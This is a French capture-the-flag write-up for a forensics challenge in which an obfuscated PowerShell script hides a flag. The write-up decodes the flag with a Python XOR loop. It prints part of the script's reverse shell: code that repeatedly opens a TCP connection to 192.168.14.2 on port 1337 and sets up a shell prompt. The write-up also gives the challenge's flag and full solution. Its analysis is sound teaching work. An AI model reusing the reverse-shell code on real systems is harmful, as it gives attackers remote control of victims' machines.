# Writeup - Gazette – Love (140 pts)

**Auteur:** 0xh4v3n  
**Catégorie:** Forensics / Reverse Engineering  
**Points:** 140

## Description du challenge

> On the eve of Valentine's Day, a Windows machine appears to have received a rather unusual message. No card, no flowers, but a PowerShell script executed surreptitiously, leaving behind a log file far too verbose to keep a secret.
> Behind a persistent connection and carefully concealed code lies a message. A fragmented, altered message, deliberately rendered unreadable to escape prying eyes.

Le challenge nous fournit un fichier PowerShell obfusqué nommé `payload_obfuscated.ps1`.

## Analyse du fichier

En ouvrant le fichier, on découvre un script PowerShell qui implémente un reverse shell :

```powershell
# Reverse Shell PowerShell avec flag obfusqué
do {
    $TCPClient = New-Object Net.Sockets.TCPClient('192.168.14.2', 1337)
} until ($TCPClient.Connected)

$NetworkStream = $TCPClient.GetStream()
$StreamWriter = New-Object IO.StreamWriter($NetworkStream)

function WriteToStream ($String) {
    [byte[]]$script:Buffer = 0..$TCPClient.ReceiveBufferSize | % {0}
    $StreamWriter.Write($String + 'SHELL> ')
    $StreamWriter.Flush()
}
```

Le script établit une connexion TCP persistante vers `192.168.14.2:1337` et crée un shell interactif.

### L'obfuscation du flag

La partie intéressante se trouve aux lignes 16-21 :

```powershell
# Flag obfusqué avec XOR
$l = 0x48, 0x42, 0x56, 0x45, 0x7F, 0x42, 0x35, 0x73, 0x25, 0x5F, 0x3E, 0x67, 0x3F, 0x63, 0x7A, 0x3E, 0x7E, 0x22, 0x6E, 0x44, 0x7C, 0x26, 0x64, 0x24, 0x35, 0x56, 0x78, 0x71, 0x2F, 0x7E, 0x6A, 0x40, 0x6C, 0x11, 0x54, 0x10, 0x9, 0x16, 0x57, 0x78, 0x7C, 0x5B, 0x5F, 0x18, 0x51

$s = ""
for ($i = 0; $i -lt 45; $i++) {
    $s += [char]([int]$l[$i] -bxor $i)
}

WriteToStream $s
```

Le flag est stocké sous forme d'un tableau de 45 bytes en hexadécimal. Chaque byte est ensuite désobfusqué en appliquant une opération XOR avec son index (position dans le tableau).

## Solution

### Comprendre l'algorithme XOR

L'opération utilisée est : `byte_déchiffré = byte_chiffré XOR index`

Pour chaque position `i` de 0 à 44 :
- On prend le byte à la position `i` du tableau `$l`
- On applique un XOR avec `i`
- On convertit le résultat en caractère

### Script de déchiffrement

On peut reproduire cette opération avec un simple script Python :

```python
# Le tableau de bytes obfusqués
l = [0x48, 0x42, 0x56, 0x45, 0x7F, 0x42, 0x35, 0x73, 0x25, 0x5F, 0x3E, 0x67, 
     0x3F, 0x63, 0x7A, 0x3E, 0x7E, 0x22, 0x6E, 0x44, 0x7C, 0x26, 0x64, 0x24, 
     0x35, 0x56, 0x78, 0x71, 0x2F, 0x7E, 0x6A, 0x40, 0x6C, 0x11, 0x54, 0x10, 
     0x9, 0x16, 0x57, 0x78, 0x7C, 0x5B, 0x5F, 0x18, 0x51]

# XOR chaque byte avec son index
s = ""
for i in range(45):
    s += chr(l[i] ^ i)

print(s)
```

### Résultat

L'exécution du script révèle le flag :

```
HCTF{G3t-V4l3nt1n3|Wh3r3-Obj3ct_L0v3-3q_Tru3}
```

## Explication du flag

Le flag est un jeu de mots basé sur les cmdlets PowerShell :

- **Get-Valentine** → `G3t-V4l3nt1n3` : Cmdlet fictif pour "obtenir un(e) Valentine"
- **Where-Object** → `Wh3r3-Obj3ct` : Cmdlet PowerShell pour filtrer des objets
- **Love -eq $True** → `L0v3-3q_Tru3` : Condition PowerShell signifiant "l'amour est vrai"

C'est une déclaration d'amour en PowerShell : "Obtiens ta Valentine où l'amour est vrai" !

## Flag

```
HCTF{G3t-V4l3nt1n3|Wh3r3-Obj3ct_L0v3-3q_Tru3}
```

## Outils utilisés

- Éditeur de texte pour analyser le script PowerShell
- Python pour déchiffrer le XOR

## Leçons apprises

- L'obfuscation XOR simple peut être facilement inversée si on connaît l'algorithme
- Les scripts malveillants cachent souvent des informations via des opérations cryptographiques basiques
- PowerShell est un langage puissant pour le scripting Windows et peut être utilisé pour des reverse shells


**Solved by:** S!!d 
